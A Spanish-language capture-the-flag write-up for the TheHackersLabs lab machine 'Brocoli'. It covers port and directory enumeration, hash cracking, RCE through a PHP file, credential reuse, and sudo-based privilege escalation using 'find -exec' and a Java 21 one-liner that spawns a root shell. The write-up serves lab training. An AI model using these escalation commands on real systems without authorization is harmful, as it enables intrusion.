# 🥦 Brocoli – TheHackersLabs Write-up

## 📌 Información general
- **Plataforma:** TheHackersLabs  
- **Máquina:** Brocoli  
- **Sistema Operativo:** Linux (Ubuntu)  
- **Dificultad:** Facil  
- **Objetivo:** Obtener acceso root  

---

## 🔍 Enumeración inicial

### Descubrimiento de host
Se identificó la IP de la máquina víctima dentro de la red local.

### Escaneo de puertos
```bash
nmap -p- -T4 <IP>
```

Puertos relevantes detectados:
- **22/tcp** – SSH
- **80/tcp** – Servicio HTTP

---

## 🌐 Enumeración web

Se accedió al servicio web y se realizó fuzzing de directorios:

```bash
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt
```

Directorios interesantes:
- `/uploads/`

Dentro de `/uploads/` se encontraron:
- `brocoli.php`
- `informebrocoli.txt`

El archivo `informebrocoli.txt` contenía un hash **MD5**, que fue crackeado para obtener una contraseña.

---

## 🧑‍💻 Acceso inicial (www-data)

Mediante una vulnerabilidad en `brocoli.php` se logró ejecución remota de comandos (RCE), obteniendo acceso como:

```bash
whoami
www-data
```

Se estableció una **reverse shell** usando Python para mayor estabilidad.

---

## 🔎 Enumeración como www-data

Se utilizó `find` debido a restricciones de permisos:

```bash
find /opt -type f 2>/dev/null
```

Archivo encontrado:
- `/opt/credenciales.txt`

Contenido:
```
Usuario: brocoli
Contraseña: megustalafruta
```

---

## 🔑 Escalada a usuario brocoli

```bash
su brocoli
```

Credenciales reutilizadas permitieron el acceso exitoso.

---

## 🔁 Escalada lateral a brocolon

Revisión de privilegios sudo:

```bash
sudo -l
```

Salida relevante:
```
(brocolon) NOPASSWD: /usr/bin/find
```

Explotación con GTFOBins:

```bash
cd /tmp
sudo -u brocolon /usr/bin/find . -exec /bin/bash \; -quit
```

Usuario obtenido:
```bash
whoami
brocolon
```

### 📁 User flag
```bash
cat /home/brocolon/user.txt
```

---

## 👑 Escalada final a root

Revisión de sudo:

```bash
sudo -l
```

Salida:
```
(ALL : ALL) NOPASSWD: /usr/bin/java
```

Debido a que el sistema utiliza **Java 21**, se utilizó ejecución directa de código fuente sin compilación:

```bash
sudo /usr/bin/java --source 21 <(echo 'ProcessBuilder pb=new ProcessBuilder("/bin/bash"); pb.inheritIO(); pb.start();')
```

Confirmación:
```bash
whoami
root
```

---

## 🏴 Root flag

```bash
cat /root/root.txt
```

Flag:
```
xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
```

---

## 🎉 Conclusión

La máquina **Brocoli** permitió practicar:
- Enumeración sin permisos de listado
- Uso correcto de `find`
- Reutilización de credenciales
- Lectura detallada de `sudo -l`
- Uso de GTFOBins adaptado a versiones modernas (Java 21)

Máquina completamente comprometida con éxito.

---
